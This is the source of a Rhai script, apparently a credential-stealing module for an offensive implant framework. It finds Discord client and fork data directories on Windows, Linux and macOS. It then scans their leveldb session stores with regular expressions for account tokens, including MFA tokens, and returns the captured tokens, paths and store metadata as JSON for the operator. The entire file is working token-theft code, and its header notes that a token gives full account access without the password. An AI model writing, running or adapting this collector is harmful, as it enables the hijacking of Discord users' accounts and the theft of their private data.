// cred_discord.rhai - Discord session-token collector.
//
// BLUF: locates Discord client data for the current user, scans the local
// leveldb session stores for account tokens, and returns the tokens plus
// session-store paths and sizes as one JSON document. A captured token
// gives full account access without the password.
//
// Coverage:
// - discord, discordcanary, discordptb, discorddevelopment
// - fork auto-discovery: any roaming directory named "*discord*" that is
// not a main client (Vencord, OpenAsar and similar mods live there)
// - BetterDiscord client-mod directory (reported, not token-scanned)
// - Windows, Linux and macOS layouts
//
// Token format checks follow the reference rules: a standard token is
// "[MN]<23 base62>.<6 word>.<27 word>" (59 chars), an MFA token is
// "mfa.<84 word>" (88 chars). Matches with the wrong length are dropped.
// Only files of 256 KiB or less are scanned. Directories that do not exist
// are reported as absent, never as errors.
//
// Note: scan loops live at script top level on purpose - the Rhai engine
// allows deeper expressions there than inside fn bodies, and the debug
// test profile halves the fn-body budget.
//
// Usage:
// cred_discord -> resolve the home directory from the environment
// cred_discord <home> -> explicit home directory (tests, mounted images)
//
// Output: one JSON document on stdout (lands in the Jobs panel / history).

let token_re = "(mfa\\.[\\w-]{84}|[MN][A-Za-z0-9]{23}\\.[\\w-]{6}\\.[\\w-]{27})";
let max_scan_bytes = 262144;     // 256 KiB per file
let max_scan_files = 400;        // per directory tree
let max_list = 64;               // store listing entries per client
let max_depth = 4;               // walk depth inside a client directory

fn esc(s) {
    // String.replace mutates in place and returns () in this rhai build.
    s.replace("\\", "\\\\");
    s.replace("\"", "\\\"");
    s.replace("\n", "\\n");
    s.replace("\r", "\\r");
    s.replace("\t", "\\t");
    return s;
}

fn env_or(name, fallback) {
    let v = internal_env(name);
    if v == "Not Found" || v == "" { return fallback; }
    return v;
}

// Directory listing as a Rhai array of [name, is_dir, size]. Empty on error.
fn ls_entries(dir) {
    let out = [];
    let listing = internal_ls(dir);
    if listing.starts_with("Error") { return out; }
    if internal_json_get(listing, "error") != "null" { return out; }
    let i = 0;
    loop {
        let name = internal_json_get(listing, i + ".name");
        if name == "null" { break; }
        let is_dir = internal_json_get(listing, i + ".is_dir") == "true";
        let size = parse_int(internal_json_get(listing, i + ".size"));
        out.push([name, is_dir, size]);
        i += 1;
        if i >= 2000 { break; }
    }
    return out;
}

fn valid_token(t) {
    if t.starts_with("mfa.") { return t.len() == 88; }
    return t.len() == 59;
}

// JSON array of quoted strings from a Rhai array.
fn json_str_array(arr) {
    let out = "[";
    for t in arr {
        if out != "[" { out += ","; }
        out += "\"" + esc(t) + "\"";
    }
    return out + "]";
}

// Store metadata for one leveldb directory (session replay surface).
fn store_info(dir, list_cap) {
    if internal_exists(dir) != "true" { return "{\"present\":false}"; }
    let entries = ls_entries(dir);
    let files = 0;
    let bytes = 0;
    let names = "";
    for e in entries {
        let is_d = e[1];
        if is_d { continue; }
        files += 1;
        bytes += e[2];
        if files <= list_cap {
            if names != "" { names += ","; }
            names += "\"" + esc(e[0]) + "\"";
        }
    }
    return "{\"present\":true,\"path\":\"" + esc(dir) + "\",\"files\":" + files +
           ",\"bytes\":" + bytes + ",\"names\":[" + names + "]}";
}

// ── Platform layout ────────────────────────────────────────────────────
let is_windows = internal_env("OS") == "Windows_NT";
let is_mac = !is_windows && internal_exists("/System/Library/CoreServices") == "true";
let sep = if is_windows { "\\" } else { "/" };
let platform = if is_windows { "windows" } else if is_mac { "macos" } else { "linux" };

let home = if args.len() > 0 { args[0] } else {
    env_or(if is_windows { "USERPROFILE" } else { "HOME" }, "")
};
if home == "" { return "cred_discord: could not determine a home directory"; }

let roaming = if is_windows { env_or("APPDATA", home + sep + "AppData" + sep + "Roaming") }
    else if is_mac { home + sep + "Library" + sep + "Application Support" }
    else { env_or("XDG_CONFIG_HOME", home + sep + ".config") };
let local = if is_windows { env_or("LOCALAPPDATA", home + sep + "AppData" + sep + "Local") }
    else if is_mac { roaming }
    else { home + sep + ".local" + sep + "share" };

print_log("cred_discord: scanning " + platform + " layout under " + roaming);

// ── Scan targets: main clients, then forks ─────────────────────────────
let client_names = if is_windows {
    ["Discord", "discordcanary", "discordptb", "discorddevelopment"]
} else {
    ["discord", "discordcanary", "discordptb", "discorddevelopment"]
};

// Build the fork list first so targets carry a "kind" flag.
let fork_names = [];
for e in ls_entries(roaming) {
    let is_d = e[1];
    if !is_d { continue; }
    let ln = e[0].to_lower();
    if !ln.contains("discord") || ln == "betterdiscord" { continue; }
    let main = false;
    for name in client_names {
        if ln == name.to_lower() { main = true; break; }
    }
    if main { continue; }
    fork_names.push(e[0]);
}

// Scan jobs: [kind ("client"|"fork"), display name, root path]
let jobs = [];
for name in client_names { jobs.push(["client", name, roaming + sep + name]); }
for name in fork_names { jobs.push(["fork", name, roaming + sep + name]); }

let clients = "[";
let forks = "[";
let total_tokens = 0;
let present_count = 0;

for job in jobs {
    let kind = job[0];
    let name = job[1];
    let base = job[2];
    let present = internal_exists(base) == "true";
    if !present {
        if kind == "client" {
            if clients != "[" { clients += ","; }
            clients += "{\"name\":\"" + name + "\",\"present\":false}";
        }
        continue;
    }

    // aokigahara also scans %LOCALAPPDATA%\Discord (module loader cache).
    let roots = [base];
    if is_windows && name == "Discord" { roots.push(local + sep + "Discord"); }

    // Bounded token scan over the client tree (top level for the
    // expression-depth budget; see header note).
    let tokens = [];
    let scanned = 0;
    for root in roots {
        let stack = [[root, 0]];
        while stack.len() > 0 {
            if scanned >= max_scan_files { break; }
            let item = stack.pop();
            let d = item[0];
            let depth = item[1];
            let depth_next = depth + 1;
            for e in ls_entries(d) {
                let ename = e[0];
                let eisdir = e[1];
                let esize = e[2];
                let full = d + sep + ename;
                if eisdir {
                    if depth < max_depth { stack.push([full, depth_next]); }
                    continue;
                }
                let ln = ename.to_lower();
                let scannable = ln.ends_with(".log") || ln.ends_with(".ldb")
                             || ln.ends_with(".txt") || ln.ends_with(".json");
                if !scannable { continue; }
                if esize <= 0 || esize > max_scan_bytes { continue; }
                scanned += 1;
                let content = internal_read(full);
                if content.starts_with("Error:") { continue; }
                let hits = internal_regex_findall(token_re, content);
                if hits.starts_with("Error") { continue; }
                let i = 0;
                loop {
                    let t = internal_json_get(hits, i + "");
                    if t == "null" { break; }
                    if valid_token(t) && !(t in tokens) { tokens.push(t); }
                    i += 1;
                }
            }
        }
    }

    if kind == "client" {
        present_count += 1;
        total_tokens += tokens.len();
        if clients != "[" { clients += ","; }
        clients += "{\"name\":\"" + name + "\",\"present\":true,\"root\":\"" + esc(base) +
                   "\",\"tokens\":" + json_str_array(tokens) +
                   ",\"files_scanned\":" + scanned +
                   ",\"store\":" + store_info(base + sep + "Local Storage" + sep + "leveldb", max_list) + "}";
    } else {
        total_tokens += tokens.len();
        if forks != "[" { forks += ","; }
        forks += "{\"name\":\"" + esc(name) + "\",\"present\":true,\"tokens\":" +
                 json_str_array(tokens) + ",\"files_scanned\":" + scanned + "}";
    }
}
clients += "]";
forks += "]";

// ── Client mods ────────────────────────────────────────────────────────
let bd_dir = roaming + sep + "BetterDiscord";
let mods = "{\"present\":false}";
if internal_exists(bd_dir) == "true" {
    let n = ls_entries(bd_dir).len();
    mods = "{\"present\":true,\"path\":\"" + esc(bd_dir) + "\",\"entries\":" + n + "}";
}

print_log("cred_discord: " + present_count + " client(s), " + total_tokens + " token(s)");
return "{\"source\":\"discord\",\"platform\":\"" + platform + "\",\"home\":\"" + esc(home) +
       "\",\"clients_present\":" + present_count +
       ",\"token_count\":" + total_tokens +
       ",\"clients\":" + clients +
       ",\"forks\":" + forks +
       ",\"mods\":{\"betterdiscord\":" + mods + "}}";
